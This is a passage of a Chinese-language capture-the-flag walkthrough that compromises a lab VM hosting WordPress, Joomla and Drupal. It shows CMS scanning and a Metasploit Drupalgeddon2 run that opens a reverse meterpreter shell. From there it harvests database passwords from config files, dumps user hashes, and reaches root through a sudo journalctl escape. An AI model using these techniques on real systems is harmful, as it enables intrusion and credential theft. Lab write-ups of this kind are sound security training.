[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <================================================================================> (10 / 10) 100.00% Time: 00:00:00
[i] User(s) Identified:

[+] wordpress_admin
 | Found By: Wp Json Api (Aggressive Detection)
 |  - http://192.168.31.80:5000/wp-json/wp/v2/users/?per_page=100&page=1
 | Confirmed By:
 |  Rss Generator (Aggressive Detection)
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] WPScan DB API OK
 | Plan: free
 | Requests Done (during the scan): 3
 | Requests Remaining: 22

[+] Finished: Mon May 19 10:24:26 2025
[+] Requests Done: 110919
[+] Cached Requests: 11
[+] Data Sent: 33.69 MB
[+] Data Received: 49.999 MB
[+] Memory used: 448.949 MB
[+] Elapsed time: 00:10:13
```

然后这些洞没有太能用的

![截图 1](assets/001.png)

点搜索会出来这个，我们添加域名 fsociety.web

![截图 2](assets/002.png)

用了 drupal 7 (好像)

```text
$ cmseek -u http://192.168.31.80:8081/
 ___ _  _ ____ ____ ____ _  _
|    |\/| [__  |___ |___ |_/  by @r3dhax0r
|___ |  | ___| |___ |___ | \_ Version 1.1.3 K-RONA


 [+]  Deep Scan Results  [+]

[✔] Target: http://192.168.31.80:8081
[✔] Detected CMS: Joomla
[✔] CMS URL: https://joomla.org
[✔] Joomla Version: 3.4.3
[✔] Readme file: http://192.168.31.80:8081/README.txt
[✔] Admin URL: http://192.168.31.80:8081administrator
...


    ____  _____  _____  __  __  ___   ___    __    _  _
   (_  _)(  _  )(  _  )(  \/  )/ __) / __)  /__\  ( \( )
  .-_)(   )(_)(  )(_)(  )    ( \__ \( (__  /(__)\  )  (
  \____) (_____)(_____)(_/\/\_)(___/ \___)(__)(__)(_)\_)
                        (1337.today)

    --=[OWASP JoomScan
    +---++---==[Version : 0.0.7
    +---++---==[Update Date : [2018/09/23]
    +---++---==[Authors : Mohammad Reza Espargham , Ali Razmjoo
    --=[Code name : Self Challenge
    @OWASP_JoomScan , @rezesp , @Ali_Razmjo0 , @OWASP

Processing http://192.168.31.80:8081/ ...



[+] FireWall Detector
[++] Firewall not detected

[+] Detecting Joomla Version
[++] Joomla 3.4.3

[+] Core Joomla Vulnerability
[++] Joomla! 3.2.x < 3.4.4 - SQL Injection
EDB : https://www.exploit-db.com/exploits/38534/

Joomla! Core Remote Privilege Escalation Vulnerability
CVE : CVE-2016-9838
EDB : https://www.exploit-db.com/exploits/41157/

Joomla! Core Cross Site Scripting Vulnerability
CVE : CVE-2015-6939
http://packetstormsecurity.com/files/133907/Joomla-CMS-3.4.3-Cross-Site-Scripting.html
https://developer.joomla.org/security-centre/626-20150908-core-xss-vulnerability.html

Joomla! Core Security Bypass Vulnerability
CVE : CVE-2015-7859
https://developer.joomla.org/security-centre/629-20151002-core-acl-violations.html

Joomla! Directory Traversal Vulnerability
CVE : CVE-2015-8565
https://developer.joomla.org/security-centre/635-20151214-core-directory-traversal-2.html

Joomla! Directory Traversal Vulnerability
CVE : CVE-2015-8564
https://developer.joomla.org/security-centre/634-20151214-core-directory-traversal.html

Joomla! Core Cross Site Request Forgery Vulnerability
CVE : CVE-2015-8563
https://developer.joomla.org/security-centre/633-20151214-core-csrf-hardening.html

Joomla! Information Disclosure Vulnerability
CVE : CVE-2016-9837
https://developer.joomla.org/security-centre/666-20161203-core-information-disclosure.html

PHPMailer Remote Code Execution Vulnerability
CVE : CVE-2016-10033
https://www.rapid7.com/db/modules/exploit/multi/http/phpmailer_arg_injection
https://github.com/opsxcq/exploit-CVE-2016-10033
EDB : https://www.exploit-db.com/exploits/40969/

PPHPMailer Incomplete Fix Remote Code Execution Vulnerability
CVE : CVE-2016-10045
https://www.rapid7.com/db/modules/exploit/multi/http/phpmailer_arg_injection
EDB : https://www.exploit-db.com/exploits/40969/



[+] Checking apache info/status files
[++] Readable info/status files are not found

[+] admin finder
[++] Admin page : http://192.168.31.80:8081/administrator/

[+] Checking robots.txt existing
[++] robots.txt is found
path : http://192.168.31.80:8081/robots.txt

Interesting path found from robots.txt
http://192.168.31.80:8081/joomla/administrator/
http://192.168.31.80:8081/administrator/
http://192.168.31.80:8081/bin/
http://192.168.31.80:8081/cache/
http://192.168.31.80:8081/cli/
http://192.168.31.80:8081/components/
http://192.168.31.80:8081/includes/
http://192.168.31.80:8081/installation/
http://192.168.31.80:8081/language/
http://192.168.31.80:8081/layouts/
http://192.168.31.80:8081/libraries/
http://192.168.31.80:8081/logs/
http://192.168.31.80:8081/modules/
http://192.168.31.80:8081/plugins/
http://192.168.31.80:8081/tmp/


[+] Finding common backup files name
[++] Backup files are not found

[+] Finding common log files name
[++] error log is not found

[+] Checking sensitive config.php.x file
[++] Readable config files are not found


Your Report : reports/192.168.31.80:8081/
```

9001 是个 drupal

![截图 3](assets/003.png)

这里有一个扫描项目 https://github.com/SamJoan/droopescan

```text
$ droopescan scan -u http://fsociety.web:9001/
/home/dingtom/.local/bin/droopescan:4: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  __import__('pkg_resources').require('droopescan==1.45.1')
[+] Site identified as drupal.
[+] Plugins found:
    profile http://fsociety.web:9001/modules/profile/
    php http://fsociety.web:9001/modules/php/
    image http://fsociety.web:9001/modules/image/

[+] Themes found:
    seven http://fsociety.web:9001/themes/seven/
    garland http://fsociety.web:9001/themes/garland/

[+] Possible version(s):
    7.54

[+] Possible interesting urls found:
    Default changelog file - http://fsociety.web:9001/CHANGELOG.txt
```

drupal 洞还是不少的

```text
$ searchsploit drupal 7.54
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                                                                                                                                |  Path
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ ---------------------------------
Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code (Metasploit)                                                                                                      | php/webapps/44557.rb
Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code (Metasploit)                                                                                                      | php/webapps/44557.rb
Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code Execution (PoC)                                                                                                   | php/webapps/44542.txt
Drupal < 7.58 / < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution                                                                                           | php/webapps/44449.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution (Metasploit)                                                                                       | php/remote/44482.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution (Metasploit)                                                                                       | php/remote/44482.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution (PoC)                                                                                              | php/webapps/44448.py
Drupal < 8.5.11 / < 8.6.10 - RESTful Web Services unserialize() Remote Command Execution (Metasploit)                                                                         | php/remote/46510.rb
Drupal < 8.5.11 / < 8.6.10 - RESTful Web Services unserialize() Remote Command Execution (Metasploit)                                                                         | php/remote/46510.rb
Drupal < 8.6.10 / < 8.5.11 - REST Module Remote Code Execution                                                                                                                | php/webapps/46452.txt
Drupal < 8.6.9 - REST Module Remote Code Execution                                                                                                                            | php/webapps/46459.py
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ ---------------------------------
Shellcodes: No Results
Papers: No Results
```

Drupalgeddon 比较出名

![截图 4](assets/004.png)

```text
msf6 > search Drupalgeddon

Matching Modules
================

   #   Name                                      Disclosure Date  Rank       Check  Description
   -   ----                                      ---------------  ----       -----  -----------
   0   exploit/unix/webapp/drupal_drupalgeddon2  2018-03-28       excellent  Yes    Drupal Drupalgeddon 2 Forms API Property Injection
   1     \_ target: Automatic (PHP In-Memory)    .                .          .      .
   2     \_ target: Automatic (PHP Dropper)      .                .          .      .
   3     \_ target: Automatic (Unix In-Memory)   .                .          .      .
   4     \_ target: Automatic (Linux Dropper)    .                .          .      .
   5     \_ target: Drupal 7.x (PHP In-Memory)   .                .          .      .
   6     \_ target: Drupal 7.x (PHP Dropper)     .                .          .      .
   7     \_ target: Drupal 7.x (Unix In-Memory)  .                .          .      .
   8     \_ target: Drupal 7.x (Linux Dropper)   .                .          .      .
   9     \_ target: Drupal 8.x (PHP In-Memory)   .                .          .      .
   10    \_ target: Drupal 8.x (PHP Dropper)     .                .          .      .
   11    \_ target: Drupal 8.x (Unix In-Memory)  .                .          .      .
   12    \_ target: Drupal 8.x (Linux Dropper)   .                .          .      .
   13    \_ AKA: SA-CORE-2018-002                .                .          .      .
   14    \_ AKA: Drupalgeddon 2                  .                .          .      .


Interact with a module by name or index. For example info 14, use 14 or use exploit/unix/webapp/drupal_drupalgeddon2

msf6 > use exploit/unix/webapp/drupal_drupalgeddon2
[*] No payload configured, defaulting to php/meterpreter/reverse_tcp
msf6 exploit(unix/webapp/drupal_drupalgeddon2) > show options

Module options (exploit/unix/webapp/drupal_drupalgeddon2):

   Name         Current Setting  Required  Description
   ----         ---------------  --------  -----------
   DUMP_OUTPUT  false            no        Dump payload command output
   PHP_FUNC     passthru         yes       PHP function to execute
   Proxies                       no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS                        yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT        80               yes       The target port (TCP)
   SSL          false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI    /                yes       Path to Drupal install
   VHOST                         no        HTTP server virtual host


Payload options (php/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  192.168.31.187   yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic (PHP In-Memory)



View the full module info with the info, or info -d command.

msf6 exploit(unix/webapp/drupal_drupalgeddon2) > set rport 9001
rport => 9001
msf6 exploit(unix/webapp/drupal_drupalgeddon2) > set rhosts 192.168.31.80
rhosts => 192.168.31.80
msf6 exploit(unix/webapp/drupal_drupalgeddon2) > exploit

[*] Started reverse TCP handler on 192.168.31.187:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable.
[*] Sending stage (40004 bytes) to 192.168.31.80
[*] Meterpreter session 1 opened (192.168.31.187:4444 -> 192.168.31.80:50518) at 2025-05-22 03:04:51 -0400

meterpreter > shell -t
[*] env TERM=xterm HISTFILE= /usr/bin/script -qc /bin/bash /dev/null
Process 2458 created.
Channel 0 created.
www-data@vuln_cms:~/html/drupal$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

用 linpeas 看到了一些密码

```text
╔══════════╣ Searching passwords in config PHP files
/var/www/html/drupal/sites/default/settings.php:      'password' => 'p@$$_C!rUP@!_cM5',
/var/www/html/drupal/sites/default/settings.php: *     'password' => 'password',
/var/www/html/drupal/sites/default/settings.php: *   'password' => 'password',
/var/www/html/joomla/configuration.php: public $password = 'j00m1_@_dBpA$$';
/var/www/html/joomla/libraries/joomla/log/logger/database.php:                  $this->password = null;
/var/www/html/joomla/libraries/joomla/log/logger/database.php:                  'password' => $this->password,
/var/www/html/wordpress/public_html/wp-admin/setup-config.php:          $pwd    = trim( wp_unslash( $_POST['pwd'] ) );

(remote) www-data@vuln_cms:/tmp$ cat /var/www/html/drupal/sites/default/settings.php
...
$databases = array (
  'default' =>
  array (
    'default' =>
    array (
      'database' => 'drupal_db',
      'username' => 'drupal_admin',
      'password' => 'p@$$_C!rUP@!_cM5',
      'host' => 'localhost',
      'port' => '',
      'driver' => 'mysql',
      'prefix' => '',
    ),
  ),
);
...

(remote) www-data@vuln_cms:/tmp$ cat /var/www/html/joomla/configuration.php
...
        public $debug_lang = '0';
        public $dbtype = 'mysqli';
        public $host = 'localhost';
        public $user = 'joomla_admin';
        public $password = 'j00m1_@_dBpA$$';

...



MariaDB [joomla_db]> select * from hs23w_users;
+----+------------+-----------------+-------------------------+--------------------------------------------------------------+-------+-----------+---------------------+---------------------+------------+----------------------------------------------------------------------------------------------+---------------------+------------+--------+------+--------------+
| id | name       | username        | email                   | password                                                     | block | sendEmail | registerDate        | lastvisitDate       | activation | params                                                                                       | lastResetTime       | resetCount | otpKey | otep | requireReset |
+----+------------+-----------------+-------------------------+--------------------------------------------------------------+-------+-----------+---------------------+---------------------+------------+----------------------------------------------------------------------------------------------+---------------------+------------+--------+------+--------------+
| 46 | Super User | joomlaCMS_admin | Fluntence54@armyspy.com | $2y$10$EYc6SKfMLzlLE/IcD9a6XeAe2Uv7WTBFlbbqRrnpht1K0M1bLrWee |     0 |         1 | 2021-05-29 10:08:24 | 2021-05-31 09:14:41 | 0          |                                                                                              | 0000-00-00 00:00:00 |          0 |        |      |            0 |
| 47 | elliot     | elliot          | 5T3e!_M0un7i@N          | $2y$10$jddnEQpjriJX9jPxh6C/hOag4ZZXae4iVhL7GVRPC9SHWgqbi4SYy |     1 |         0 | 2021-05-31 09:16:30 | 0000-00-00 00:00:00 |            | {"admin_style":"","admin_language":"","language":"","editor":"","helpsite":"","timezone":""} | 0000-00-00 00:00:00 |          0 |        |      |            0 |
+----+------------+-----------------+-------------------------+--------------------------------------------------------------+-------+-----------+---------------------+---------------------+------------+----------------------------------------------------------------------------------------------+---------------------+------------+--------+------+--------------+

(remote) www-data@vuln_cms:/tmp$ su elliot
Password: 5T3e!_M0un7i@N
elliot@vuln_cms:/tmp$ id
uid=1001(elliot) gid=1001(elliot) groups=1001(elliot)
```

这是一个 rbash 不太好用，我们用 ssh 上去

```text
$ ssh elliot@fsociety.web -t bash
elliot@vuln_cms:~$ cat user.txt
9046628504775551

elliot@vuln_cms:/home/tyrell$ id ghost
uid=1000(ghost) gid=1000(ghost) groups=1000(ghost),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
elliot@vuln_cms:/home/tyrell$ id tyrell
uid=1002(tyrell) gid=1002(tyrell) groups=1002(tyrell)
```

我们大概率要去 tyrell 下

```text
find / -user tyrell 2>/dev/null
```

这个太多了，很难找

```text
find / iname "*tyrell*" 2>/dev/null
grep -Pnir 'tyrell' / 2>/dev/null

elliot@vuln_cms:/var/www/html/drupal$ find / -iname "*tyrell*" 2>/dev/null
/home/tyrell
/var/www/html/drupal/misc/tyrell.pass

elliot@vuln_cms:/var/www/html/drupal$ cat /var/www/html/drupal/misc/tyrell.pass
Username: tyrell
Password: mR_R0bo7_i5_R3@!_

elliot@vuln_cms:/var/www/html/drupal$ su tyrell
Password: mR_R0bo7_i5_R3@!_

tyrell@vuln_cms:~$ sudo -l
Matching Defaults entries for tyrell on vuln_cms:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User tyrell may run the following commands on vuln_cms:
    (root) NOPASSWD: /bin/journalctl
tyrell@vuln_cms:~$ sudo /bin/journalctl
!bash

root@vuln_cms:~# id
uid=0(root) gid=0(root) groups=0(root)
root@vuln_cms:/root# cat root.txt
4359537020406305
```
